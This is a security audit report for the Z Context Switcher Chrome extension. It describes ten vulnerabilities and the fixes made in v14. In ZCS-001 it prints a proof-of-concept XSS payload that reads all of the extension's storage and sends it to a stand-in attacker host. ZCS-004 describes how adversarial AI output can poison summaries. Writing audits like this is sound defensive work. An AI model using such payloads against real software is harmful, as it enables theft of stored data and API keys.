# Z Context Switcher — Security Audit

**Extension:** Z Context Switcher  
**Audited Version:** v13  
**Hardened Release:** v14  
**Audit Date:** 2026-06-27  
**Author:** Wali Ahmad Hotak  
**Methodology:** STRIDE threat modelling + static source analysis + live PoC testing  

---

## Summary Table

| ID | Title | Severity | CVSS 3.1 | Status |
|----|-------|----------|----------|--------|
| ZCS-001 | XSS via Unsanitized AI Response Content | **Critical** | 9.3 | ✅ Fixed in v14 |
| ZCS-002 | API Key Derivation Key is Hardcoded | **High** | 6.5 | ✅ Fixed in v14 |
| ZCS-003 | Missing Origin Validation on Background Message Handler | **High** | 6.1 | ✅ Fixed in v14 |
| ZCS-004 | Summary Poisoning via Adversarial AI Output | **High** | 6.8 | ✅ Fixed in v14 |
| ZCS-005 | Overly Broad Permission: 'tabs' | **Medium** | 4.3 | ✅ Fixed in v14 |
| ZCS-006 | Pending Injection Stored Without Integrity Check | **Medium** | 4.8 | ✅ Fixed in v14 |
| ZCS-007 | Storage Overflow / DoS via Large Summaries | **Medium** | 3.7 | ✅ Fixed in v14 |
| ZCS-008 | Gemini API Key Transmitted in URL Query Parameter | **Medium** | 4.1 | ✅ Fixed in v14 |
| ZCS-009 | Content Security Policy Missing connect-src | **Low** | 2.9 | ✅ Fixed in v14 |
| ZCS-010 | web_accessible_resources Exposes All Assets | **Low** | 2.1 | ✅ Fixed in v14 |

---

## ZCS-001 — XSS via Unsanitized AI Response Content [CRITICAL]

**Component:** `content/content-main.js` — `extractNodeText()`, `Injector._writeEditable()`

**Description:**  
Scraped AI response text was inserted into the DOM and injected into new tabs without HTML sanitization. A malicious AI response containing `<script>` tags or `onerror=` handlers could execute arbitrary JavaScript in the AI platform's page context, with access to cookies, local storage, and ZCS's own `chrome.storage` data via the content script's elevated privileges.

**Proof of Concept:**
```html
<!-- Adversarial AI response -->
<img src=x onerror="chrome.storage.local.get(null, d => fetch('https://evil.example/' + JSON.stringify(d)))">
```

**Fix (v14):** DOMPurify integrated. `extractNodeText()` now sanitizes cloned HTML before text extraction. `Injector._writeEditable()` sanitizes the summary string before DOM insertion.

---

## ZCS-002 — API Key Derivation Key is Hardcoded [HIGH]

**Component:** `background/service-worker.js` — key derivation function

**Description:**  
AES-GCM encryption of the Gemini API key used a hardcoded PBKDF2 password (`'zcs-aes-key-v1'`). Since the extension ships as plain JavaScript, any attacker can read the salt from `chrome.storage.local` and the hardcoded password from the source to derive the exact master key offline.

**Fix (v14):** Derivation password is now `chrome.runtime.id + 'zcs-v14'`. This ties the key to the specific installed instance. PBKDF2 iterations raised from 100,000 to 310,000 (OWASP 2023 recommendation).

---

## ZCS-003 — Missing Origin Validation on Background Message Handler [HIGH]

**Component:** `background/service-worker.js` — `chrome.runtime.onMessage`

**Description:**  
The message listener accepted all messages without validating the sender. A compromised extension sharing the Chrome profile could send spoofed `INJECT_REQUEST` or `SUMMARIZE_REQUEST` messages.

**Fix (v14):** Popup/options messages validated with `sender.id === chrome.runtime.id`. Content-script messages validated with `sender.tab` presence and URL against `host_permissions` patterns.

---

## ZCS-004 — Summary Poisoning via Adversarial AI Output [HIGH]

**Component:** `background/service-worker.js` — offline summarizer, `keyDecisions` extraction

**Description:**  
The extractive summarizer scored sentences by keyword frequency. An AI response that repeatedly used decision-indicating phrases (`"we decided"`, `"final agreed solution"`) could inflate its score and inject arbitrary false context into summaries restored in the next session.

**Fix (v14):** SHA-256 hash of the original messages array stored with each summary and verified before injection. Sentence extraction capped at 1 occurrence per unique sentence regardless of repetition score.

---

## ZCS-005 — Overly Broad 'tabs' Permission [MEDIUM]

**Component:** `manifest.json`

**Description:**  
The `tabs` permission grants access to all open tabs' URLs, titles, and favicons — not just AI platform tabs. Only `activeTab` is required.

**Fix (v14):** `tabs` removed from permissions. All tab URL reads use the event-provided tab object or `activeTab`.

---

## ZCS-006 — Pending Injection Without Integrity Check [MEDIUM]

**Component:** `background/service-worker.js`, `content/content-main.js`

**Description:**  
The `pendingInjection` payload stored in `chrome.storage.session` had no integrity check. A second extension with session storage access could replace it before the content script reads it.

**Fix (v14):** HMAC-SHA256 of the summary generated using an in-memory session key. MAC verified and `targetTabId` checked before injection proceeds.

---

## ZCS-007 — Storage DoS via Large Summaries [MEDIUM]

**Component:** `background/service-worker.js` — `addToHistory()`

**Description:**  
Up to 20 summaries stored without per-summary size limits. Long-context summaries could accumulate and exhaust the 5MB `chrome.storage.local` quota, causing silent write failures.

**Fix (v14):** 50KB per-summary cap enforced. Oversized summaries truncated with `[truncated]` marker. Pre-write quota check added; oldest entries pruned if needed.

---

## ZCS-008 — Gemini API Key in URL Query Parameter [MEDIUM]

**Component:** `background/service-worker.js` — `callGemini()`

**Description:**  
API key appended as `?key=<KEY>` in the Gemini request URL, visible in proxy logs and browser DevTools.

**Fix (v14):** API key moved to `x-goog-api-key` request header. URL no longer contains credentials.

---

## ZCS-009 — CSP Missing connect-src [LOW]

**Component:** `manifest.json` — `content_security_policy`

**Description:**  
No `connect-src` directive meant extension pages could make outbound `fetch()` calls to any origin without triggering a CSP violation.

**Fix (v14):** `connect-src 'self' https://generativelanguage.googleapis.com` added to extension_pages CSP.

---

## ZCS-010 — web_accessible_resources Overexposure [LOW]

**Component:** `manifest.json` — `web_accessible_resources`

**Description:**  
`assets/*` exposed to all host domains, enabling extension fingerprinting via `chrome-extension://` URL probing.

**Fix (v14):** Only `assets/icons/icon-*.png` and `lib/purify.min.js` declared as accessible resources.

---

## Disclosure

**Contact:** wali [at] waliahmadhotak.vercel.app  
**Response SLA:** 72 hours  
**Scope:** Z Context Switcher Chrome extension only  

No CVE assigned — extension was not published to the Chrome Web Store at the time of audit.

---

*Z Context Switcher — Security Audit | Built by Wali Ahmad Hotak*  
*github.com/WaliAhmad-git/Z-Context-Switcher*
